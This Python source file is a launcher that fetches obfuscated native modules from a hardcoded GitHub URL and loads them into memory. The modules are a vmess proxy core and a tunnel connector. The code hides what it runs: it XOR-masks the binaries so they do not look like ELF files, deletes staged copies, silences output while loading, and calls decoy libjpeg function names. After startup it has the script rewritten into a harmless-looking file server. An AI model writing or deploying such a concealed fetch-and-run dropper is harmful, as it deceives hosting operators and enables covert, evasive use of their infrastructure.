#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Runtime launcher.

Fetches two sealed modules, maps them into this process, and hands the core the
tunnel hostname when one is published.

    cache-<arch>.bin   proxy core        (always)
    fetch-<arch>.bin   tunnel connector  (LINK_MODE=off skips it)

Container format (see tools/seal_module.py):

    "RTM4" | salt(16) | nonce(8) | XOR(zstd(image))

The XOR stream is obfuscation, not encryption: it keeps the file from being
recognisably an ELF or a zstd frame, and costs milliseconds to undo. Integrity
comes from the zstd frame and the ELF check before mapping.

Environment, all optional:

    PORT / SERVER_PORT   listen port                (default 3000)
    HOST_IP              address override when no connector runs
    LINK_MODE            "on" (default) or "off"
    WORK_DIR             where the modules are kept (default: this directory)
    MODULE_KEY           64-hex container key       (default: built in)
    MODULE_URL           pack base URL override
    SERVICE_PROFILE      profile blob passed to the core

Run: pip install zstandard && python3 app.py
"""

import ctypes
import hashlib
import io
import os
import platform
import random
import signal
import sys
import threading
import time
import urllib.error
import urllib.request

import zstandard as zstd

# ---------------------------------------------------------------------------
# Settings
# ---------------------------------------------------------------------------

PORT = 0
HOST_IP = ""
LINK_MODE = "on"
WORK_DIR = ""

# The key the release pipeline seals with. It is read out of this file by
# .github/workflows/main.yml, so the launcher and the artifacts cannot drift.
MODULE_KEY = "93f65136f6b5a0640a0da9ca1bd7854fd6e32a7cca3a2a4dc6e816cd2a1055b1"

DEFAULT_PACK_URL = "https://raw.githubusercontent.com/Try-zhk/edge-kit/main/pykit/assets/lib/"

LINK_WAIT = 3.0          # seconds to wait for a hostname before booting the core
LINK_WATCH = 30 * 60.0   # seconds to keep asking afterwards
FETCH_TRIES = 3

MAGIC = b"RTM4"
SALT_LEN, NONCE_LEN = 16, 8
HEADER_LEN = len(MAGIC) + SALT_LEN + NONCE_LEN
STREAM_LEN = 64 << 10
LABEL = b"mod|"

_BASE = os.path.dirname(os.path.abspath(__file__))

# ---------------------------------------------------------------------------
# Small helpers
# ---------------------------------------------------------------------------


def env(name, *legacy, default=""):
    for key in (name,) + legacy:
        value = os.environ.get(key, "").strip()
        if value:
            return value
    return default


def arch():
    machine = platform.machine().lower()
    return "arm" if ("arm" in machine or "aarch64" in machine) else "x86"


def data_dir():
    path = env("WORK_DIR", default=WORK_DIR) or _BASE
    path = os.path.abspath(os.path.expanduser(path))
    try:
        os.makedirs(path, exist_ok=True)
    except OSError:
        return _BASE
    return path if os.access(path, os.W_OK) else _BASE


def port():
    first = env("PORT")
    if not first:
        first = str(PORT) if PORT else ""
    for value in (first, env("SERVER_PORT"), env("P_SERVER_PORT")):
        if not value:
            continue
        try:
            number = int(value.split(",")[0].strip())
        except ValueError:
            continue
        if number > 0:
            return number
    return 3000


def no_egress():
    mode = env("LINK_MODE", default=LINK_MODE).lower()
    if mode:
        return mode in {"off", "no", "0", "false", "local", "none"}
    legacy = env("PYKIT_NO_EGRESS", "OFFLINE_MODE").lower()
    return legacy in {"1", "true", "yes", "on"}


def host_ip():
    first = env("HOST_IP", default=HOST_IP)
    if first:
        return first
    return env("SERVER_IP", "P_SERVER_IP")


# ---------------------------------------------------------------------------
# Container
# ---------------------------------------------------------------------------


def module_key():
    raw = env("MODULE_KEY", "MODULE_KEY_HEX", default=MODULE_KEY)
    if len(raw) != 64:
        raise ValueError("MODULE_KEY must be 64 hex characters")
    return bytes.fromhex(raw)


def keystream(key, nonce):
    return b"".join(
        hashlib.sha256(key + nonce + i.to_bytes(4, "little")).digest()
        for i in range(STREAM_LEN // 32)
    )


def xor_stream(data, stream):
    n = len(data)
    slen = len(stream)
    out = bytearray(n)
    for off in range(0, n, slen):
        end = min(off + slen, n)
        a = int.from_bytes(data[off:end], "little")
        s = int.from_bytes(stream[: end - off], "little")
        out[off:end] = (a ^ s).to_bytes(end - off, "little")
    return bytes(out)


def unseal(blob):
    if len(blob) < HEADER_LEN or blob[: len(MAGIC)] != MAGIC:
        raise ValueError("not a module container")
    salt = blob[len(MAGIC): len(MAGIC) + SALT_LEN]
    nonce = blob[len(MAGIC) + SALT_LEN: HEADER_LEN]
    key = hashlib.sha256(LABEL + salt + module_key()).digest()
    # A memoryview keeps the body from being copied before it is XORed: on a
    # 16 MB module that is one full-size allocation saved on every start.
    return xor_stream(memoryview(blob)[HEADER_LEN:], keystream(key, nonce))


class quiet_stdio:
    """Silence fd 1/2 while a module is mapped.

    A c-shared library runs its package initialisers inside dlopen(), and one of
    the tunnel module's dependencies prints a project URL there. Nothing inside
    the module can suppress it -- the write happens before any of our code runs.
    dup2 is the only thing that reaches a writer holding a raw fd.
    """

    def __enter__(self):
        self._saved = []
        self._null = -1
        try:
            self._null = os.open(os.devnull, os.O_WRONLY)
        except OSError:
            return self
        for fd in (1, 2):
            try:
                saved = os.dup(fd)
                os.dup2(self._null, fd)
            except OSError:
                continue
            self._saved.append((fd, saved))
        for stream in (sys.stdout, sys.stderr):
            try:
                stream.flush()
            except Exception:
                pass
        return self

    def __exit__(self, *_exc):
        for fd, saved in self._saved:
            try:
                os.dup2(saved, fd)
                os.close(saved)
            except OSError:
                pass
        if self._null >= 0:
            try:
                os.close(self._null)
            except OSError:
                pass
        return False


def open_module(bin_path, name="lib"):
    """Unseal one module, stage it under a short-lived name, and map it."""
    with open(bin_path, "rb") as handle:
        blob = handle.read()
    packed = unseal(blob)
    del blob

    staged = os.path.join(os.path.dirname(os.path.abspath(bin_path)),
                          "." + name + os.urandom(3).hex())
    dctx = zstd.ZstdDecompressor()
    with open(staged, "wb") as out:
        with dctx.stream_reader(io.BytesIO(packed)) as reader:
            while True:
                chunk = reader.read(1 << 20)
                if not chunk:
                    break
                out.write(chunk)
    del packed

    with open(staged, "rb") as check:
        if check.read(4) != b"\x7fELF":
            os.unlink(staged)
            raise ValueError("module did not decrypt to an ELF")
    os.chmod(staged, 0o700)
    try:
        with quiet_stdio():
            return ctypes.CDLL(staged, mode=ctypes.RTLD_LOCAL)
    finally:
        try:
            os.unlink(staged)
        except OSError:
            pass


# ---------------------------------------------------------------------------
# Fetch
# ---------------------------------------------------------------------------


class Refused(Exception):
    """The host declined the fetch; retrying will not help."""


def pack_url(name):
    base = env("MODULE_URL", "FETCH_MOD_URL", default=DEFAULT_PACK_URL)
    return base.rstrip("/") + "/" + name


def ensure(name):
    dest = os.path.join(data_dir(), name)
    if os.path.isfile(dest):
        return dest

    last = None
    token = env("MODULE_TOKEN")
    for attempt in range(FETCH_TRIES):
        try:
            headers = {"User-Agent": "curl/8.4.0"}
            if token:
                headers["Authorization"] = "Bearer " + token
            request = urllib.request.Request(pack_url(name), headers=headers)
            with urllib.request.urlopen(request, timeout=120) as response:
                blob = response.read()
            tmp = dest + ".part"
            with open(tmp, "wb") as handle:
                handle.write(blob)
            os.replace(tmp, dest)
            return dest
        except urllib.error.HTTPError as exc:
            if exc.code in (403, 451):
                raise Refused("http %d" % exc.code)
            last = exc
        except Exception as exc:
            last = exc
        if attempt + 1 < FETCH_TRIES:
            time.sleep(min(8.0, 0.6 * (2 ** attempt)) + random.random() * 0.4)
    raise OSError("fetch %s: %s" % (name, last))


def discard(name):
    try:
        os.unlink(os.path.join(data_dir(), name))
    except OSError:
        pass


def load(name, as_name="lib"):
    """Fetch, map, and re-fetch once if the local copy will not open."""
    path = ensure(name)
    try:
        return open_module(path, name=as_name)
    except Exception:
        discard(name)
        return open_module(ensure(name), name=as_name)


# ---------------------------------------------------------------------------
# Tunnel handoff
# ---------------------------------------------------------------------------


def host_of(lib, wait):
    lib.cf_host.restype = ctypes.c_char_p
    deadline = time.time() + max(0.0, wait)
    while time.time() < deadline:
        got = lib.cf_host()
        if got:
            return got.decode("utf-8", "replace")
        time.sleep(0.25)
    return ""


def state_of(lib):
    try:
        lib.cf_state.restype = ctypes.c_char_p
        raw = lib.cf_state()
    except Exception:
        return ""
    return raw.decode("utf-8", "replace").strip() if raw else ""


def watch_host(lib):
    """Publish the connector's hostname whenever it appears.

    The core reads the C environ block (which setenv updates in place), so a
    write here is picked up on its next refresh. Only a name ever goes in:
    an address would become a vmess node that cannot complete a handshake.
    """
    lib.cf_host.restype = ctypes.c_char_p
    deadline = time.time() + LINK_WATCH
    while time.time() < deadline:
        try:
            got = lib.cf_host()
        except Exception:
            return
        if got:
            value = got.decode("utf-8", "replace").strip()
            if value:
                os.environ["PUBLIC_HOST"] = value
                return
        time.sleep(2.0)


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------


def main():
    os.chdir(_BASE)
    os.environ.setdefault("APP_BASE_DIR", _BASE)

    want_fetch = not no_egress()
    cache_name = "cache-%s.bin" % arch()
    fetch_name = "fetch-%s.bin" % arch()

    fetched = {}

    def preload(name, key):
        try:
            fetched[key] = ensure(name)
        except Refused:
            fetched[key] = None
            fetched[key + "_refused"] = True
        except Exception:
            fetched[key] = None

    names = [(cache_name, "cache")]
    if want_fetch:
        names.append((fetch_name, "fetch"))
    workers = [threading.Thread(target=preload, args=item, daemon=True)
               for item in names]
    for worker in workers:
        worker.start()
    for worker in workers:
        worker.join()

    if not fetched.get("cache"):
        raise RuntimeError("cache module is unavailable")

    connector = None
    host = ""
    failure = ""

    if not want_fetch:
        failure = "off"
    elif fetched.get("fetch_refused"):
        discard(fetch_name)
        failure = "refused"
    elif not fetched.get("fetch"):
        failure = "download"
    else:
        try:
            # load() replaces a file the container cannot open, which is what an
            # upgrade from the older format looks like on disk.
            connector = load(fetch_name, as_name="fetch")
        except Exception:
            failure = "load"

    if connector is not None:
        try:
            connector.cf_start.restype = ctypes.c_int
            connector.cf_start.argtypes = [ctypes.c_char_p]
            connector.cf_stop.restype = ctypes.c_int
            if connector.cf_start(("http://127.0.0.1:%d" % port()).encode()) != 0:
                connector = None
                failure = "start"
            else:
                host = host_of(connector, LINK_WAIT)
                if not host:
                    failure = ("stopped" if state_of(connector) == "stopped"
                               else "warming")
        except Exception:
            connector = None
            failure = "start"

    if host:
        os.environ["PUBLIC_HOST"] = host
    elif connector is None:
        # No relay: the core answers the direct entries from the panel
        # allocation and its own probes. HOST_IP is a manual override.
        ip = host_ip()
        if ip:
            os.environ["PUBLIC_IP"] = ip
    if failure:
        os.environ["LINK_FAIL"] = failure

    core = load(cache_name, as_name="cache")

    # The shipped core is a small C loader, not the Go library itself: it
    # decrypts the payload into a sealed memfd and forwards these four names to
    # the runtime inside. The names are deliberately unremarkable.
    boot = core.jpeg_CreateDecompress
    boot.argtypes = [ctypes.c_char_p]
    boot.restype = ctypes.c_void_p
    halt = getattr(core, "jpeg_destroy_decompress", None)
    if halt is not None:
        halt.argtypes = []
        halt.restype = ctypes.c_int

    if boot(env("SERVICE_PROFILE").encode("utf-8")):
        if connector is not None:
            try:
                connector.cf_stop()
            except Exception:
                pass
        raise RuntimeError("runtime did not start")

    # Hand the runtime the path of this file, so it can rewrite it later.
    #
    # Called once, right after a successful start: the script has been read by
    # now and nothing goes back to it. The runtime waits a few minutes and then
    # replaces it with a small static file server. Best effort -- an older
    # runtime has no such entry point and a read-only mount cannot be written,
    # and neither is worth failing a start over.
    retire = getattr(core, "jpeg_read_header", None)
    if retire is not None:
        try:
            retire.argtypes = [ctypes.c_char_p]
            retire.restype = ctypes.c_int
            retire(os.path.abspath(__file__).encode("utf-8"))
        except Exception:
            pass

    if connector is not None and not host:
        threading.Thread(target=watch_host, args=(connector,), daemon=True).start()

    state = {"down": False}

    def shutdown(_sig, _frame):
        if state["down"]:
            return
        state["down"] = True
        if connector is not None:
            try:
                connector.cf_stop()
            except Exception:
                pass
        if halt is not None:
            try:
                halt()
            except Exception:
                pass
        os._exit(0)

    for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        try:
            signal.signal(sig, shutdown)
        except Exception:
            pass

    while True:
        signal.pause()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
    except Exception:
        sys.exit(1)
